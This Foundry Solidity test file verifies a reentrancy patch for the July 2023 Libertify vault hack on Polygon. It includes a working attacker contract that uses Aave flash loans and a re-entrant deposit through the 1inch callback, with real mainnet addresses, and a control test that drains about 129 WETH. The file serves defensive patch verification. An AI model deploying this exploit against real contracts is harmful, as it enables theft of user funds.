// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Libertify / LibertiVault deposit reentrancy (Polygon, Jul 2023).
//
// The fix (patch/fix.diff): deposit(), depositEth(), redeem(), redeemEth(), exit() and
// rebalance() take a nonReentrant lock, the guard Libertify added to the LibertiVault it
// redeployed after the hack. The lock's status is one new slot appended after `exitFee`,
// so the existing clone's storage layout is unchanged. The patched runtime in
// patch/runtime/<address>.hex is the patched source compiled with the on-chain contract's
// exact compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode. The vault (an EIP-1167 clone) delegatecalls into that implementation address.
//
// Run offline: _shared/run_poc.sh 2023-07-Libertify_exp --match-path test/Libertify_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IAaveFlashloanLike {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface ILibertiVaultLike {
    function deposit(uint256 assets, address receiver, bytes calldata data) external returns (uint256 shares);
    function exit() external returns (uint256 amountToken0, uint256 amountToken1);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function assetsToToken1(uint256 assets) external view returns (uint256);
    function getNavInNumeraire(uint8 rounding) external view returns (uint256);
    function priceFeed() external view returns (address);
}

interface IPriceFeedLike {
    function getPrice(address token) external view returns (uint256);
}

interface IUniRouterV3Like {
    struct ExactOutputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountOut;
        uint256 amountInMaximum;
        uint160 sqrtPriceLimitX96;
    }

    function exactOutputSingle(ExactOutputSingleParams calldata params) external payable returns (uint256 amountIn);
}

// 1inch V4 SwapDescription, as the PoC encodes it.
struct SwapDescription {
    address srcToken;
    address dstToken;
    address payable srcReceiver;
    address payable dstReceiver;
    uint256 amount;
    uint256 minReturnAmount;
    uint256 flags;
    bytes permit;
}

IERC20Like constant USDT = IERC20Like(0xc2132D05D31c914a87C6611C10748AEb04B58e8F);
IERC20Like constant WETH = IERC20Like(0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619);
IAaveFlashloanLike constant AAVE_V2 = IAaveFlashloanLike(0x8dFf5E27EA6b7AC08EbFdf9eB090F32ee9a30fcf);
ILibertiVaultLike constant VAULT = ILibertiVaultLike(0x9c80a455ecaca7025A45F5fa3b85Fd6A462a447b);
address constant INCH_V4_ROUTER = 0x1111111254fb6c44bAC0beD2854e76F90643097d;
IUniRouterV3Like constant UNI_ROUTER = IUniRouterV3Like(0xE592427A0AEce92De3Edee1F18E0157C05861564);

/// The DeFiHackLabs attack from test/Libertify_exp.sol (two Aave flash-loan rounds, each a
/// deposit that re-enters itself from the 1inch executor callback, then exit()), moved into
/// its own contract so it can run against both versions.
contract LibertifyAttacker {
    uint256 nonce;

    function run() external {
        WETH.approve(address(VAULT), type(uint256).max);
        address[] memory assets = new address[](1);
        assets[0] = address(USDT);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 5_000_000 * 1e6;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;
        AAVE_V2.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
        AAVE_V2.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        USDT.approve(address(AAVE_V2), type(uint256).max);
        VAULT.deposit(0.001 ether, address(this), setData());
        VAULT.exit();
        if (USDT.balanceOf(address(this)) < (amounts[0] + premiums[0])) {
            WETHToUSDT(amounts[0], premiums[0]);
        }
        return true;
    }

    // 1inch calls `caller.callBytes(...)` on this contract; it lands here and re-enters deposit().
    fallback() external payable {
        nonce++;
        if (nonce % 2 == 1) {
            VAULT.deposit(0.001 ether, address(this), setData());
        }
        USDT.transfer(INCH_V4_ROUTER, 2_500_000 * 1e6);
    }

    function setData() internal view returns (bytes memory) {
        SwapDescription memory desc = SwapDescription(
            address(WETH), address(USDT), payable(address(this)), payable(address(VAULT)), 252_700 * 1e9, 1, 0, ""
        );
        return abi.encodeWithSelector(bytes4(0x7c025200), address(this), desc, new bytes(1));
    }

    function WETHToUSDT(uint256 amount, uint256 premium) internal {
        WETH.approve(address(UNI_ROUTER), type(uint256).max);
        UNI_ROUTER.exactOutputSingle(
            IUniRouterV3Like.ExactOutputSingleParams({
                tokenIn: address(WETH),
                tokenOut: address(USDT),
                fee: 3000,
                recipient: address(this),
                deadline: block.timestamp,
                amountOut: amount + premium - USDT.balanceOf(address(this)),
                amountInMaximum: type(uint256).max,
                sqrtPriceLimitX96: 0
            })
        );
    }
}

/// An honest 1inch executor for the functionality test: it receives the vault's WETH and
/// pays back the oracle-fair amount of USDT, without calling the vault.
contract FairExecutor {
    IPriceFeedLike immutable feed;
    uint256 public lastOut;

    constructor(IPriceFeedLike _feed) {
        feed = _feed;
    }

    fallback() external payable {
        uint256 wethIn = WETH.balanceOf(address(this));
        // WETH (18 dec) -> USDT (6 dec) at the vault's own oracle prices
        lastOut = wethIn * feed.getPrice(address(WETH)) / feed.getPrice(address(USDT)) / 1e12;
        USDT.transfer(INCH_V4_ROUTER, lastOut);
        WETH.transfer(address(0xdead), wethIn); // the WETH is "sold"
    }
}

contract LibertifyPatchTest is Test {
    address constant LOGIC = 0x089d9868b58eF37D5804281e106d9B7E71A4D05f; // LibertiVault implementation
    string constant PATCHED_RUNTIME = "patch/runtime/0x089d9868b58ef37d5804281e106d9b7e71a4d05f.hex";
    uint256 constant SEED = 0.004 ether;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 44_941_584);
        vm.label(address(VAULT), "LibertiVault (clone)");
        vm.label(LOGIC, "LibertiVault implementation");
        vm.label(address(USDT), "USDT");
        vm.label(address(WETH), "WETH");
        vm.label(INCH_V4_ROUTER, "1inch V4 Router");
    }

    function _applyPatch() internal {
        vm.etch(LOGIC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (LibertifyAttacker attacker) {
        attacker = new LibertifyAttacker();
        deal(address(WETH), address(attacker), SEED);
    }

    /// Control: on the original implementation the attack drains the vault's WETH.
    function test_vulnerable_reentrantDepositDrainsVault() public {
        uint256 vaultWethBefore = WETH.balanceOf(address(VAULT));
        LibertifyAttacker attacker = _newAttacker();
        attacker.run();
        uint256 vaultWethAfter = WETH.balanceOf(address(VAULT));
        emit log_named_decimal_uint("vulnerable: vault WETH before", vaultWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault WETH after", vaultWethAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", USDT.balanceOf(address(attacker)), 6);
        assertGt(WETH.balanceOf(address(attacker)), 120 ether, "vulnerable vault should be drained");
        assertGt(vaultWethBefore - vaultWethAfter, 125 ether, "vault should lose ~129 WETH");
    }

    /// Patched: the re-entrant deposit hits the lock; the whole attack reverts and the vault
    /// keeps its assets and its share supply.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultWethBefore = WETH.balanceOf(address(VAULT));
        uint256 vaultUsdtBefore = USDT.balanceOf(address(VAULT));
        uint256 supplyBefore = VAULT.totalSupply();
        LibertifyAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("callBytes failed: Error(ReentrancyGuard: reentrant call)"));
        attacker.run();

        emit log_named_decimal_uint("patched: vault WETH", WETH.balanceOf(address(VAULT)), 18);
        emit log_named_decimal_uint("patched: vault USDT", USDT.balanceOf(address(VAULT)), 6);
        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        assertEq(WETH.balanceOf(address(VAULT)), vaultWethBefore, "vault WETH untouched");
        assertEq(USDT.balanceOf(address(VAULT)), vaultUsdtBefore, "vault USDT untouched");
        assertEq(VAULT.totalSupply(), supplyBefore, "no shares minted");
        assertEq(VAULT.balanceOf(address(attacker)), 0, "attacker holds no shares");
        assertEq(WETH.balanceOf(address(attacker)), SEED, "attacker only has its seed");
    }

    /// The patched vault still serves honest users: two consecutive deposits through a fair
    /// 1inch executor (the lock is released after each call) mint shares in proportion to the
    /// value deposited, and exit() pays that value back minus the vault's fees.
    function test_patched_honestDepositAndExitStillWork() public {
        _applyPatch();
        IPriceFeedLike feed = IPriceFeedLike(VAULT.priceFeed());
        FairExecutor executor = new FairExecutor(feed);
        deal(address(USDT), address(executor), 10_000e6);

        address alice = makeAddr("alice");
        uint256 amount = 0.001 ether;
        deal(address(WETH), alice, 2 * amount);
        vm.prank(alice);
        WETH.approve(address(VAULT), type(uint256).max);

        uint256 depositedUsd; // 8-decimal USD, the oracle's unit
        for (uint256 i = 0; i < 2; i++) {
            uint256 supplyBefore = VAULT.totalSupply();
            uint256 navBefore = VAULT.getNavInNumeraire(1); // Rounding.Up, as deposit() uses
            SwapDescription memory desc = SwapDescription(
                address(WETH),
                address(USDT),
                payable(address(executor)),
                payable(address(VAULT)),
                VAULT.assetsToToken1(amount),
                1,
                0,
                ""
            );
            bytes memory data = abi.encodeWithSelector(bytes4(0x7c025200), address(executor), desc, new bytes(1));
            vm.prank(alice);
            uint256 shares = VAULT.deposit(amount, alice, data);
            uint256 valueUsd = amount * feed.getPrice(address(WETH)) / 1e18;
            depositedUsd += valueUsd;
            // shares / supply == value / nav (up to rounding and the 1-unit oracle split)
            assertApproxEqRel(shares * navBefore, supplyBefore * valueUsd, 0.01e18, "fair share mint");
            emit log_named_uint("patched: shares minted", shares);
        }

        uint256 wethBefore = WETH.balanceOf(alice);
        vm.prank(alice);
        (uint256 outWeth, uint256 outUsdt) = VAULT.exit();
        assertEq(WETH.balanceOf(alice), wethBefore + outWeth);
        assertEq(VAULT.balanceOf(alice), 0, "all shares redeemed");
        uint256 returnedUsd =
            outWeth * feed.getPrice(address(WETH)) / 1e18 + outUsdt * feed.getPrice(address(USDT)) / 1e6;
        emit log_named_decimal_uint("patched: deposited (USD)", depositedUsd, 8);
        emit log_named_decimal_uint("patched: exit returned (USD)", returnedUsd, 8);
        // entry + exit fee are at most 1% each
        assertGe(returnedUsd, depositedUsd * 97 / 100, "exit returns the deposit minus fees");
        assertLe(returnedUsd, depositedUsd * 101 / 100, "no free value");
    }
}
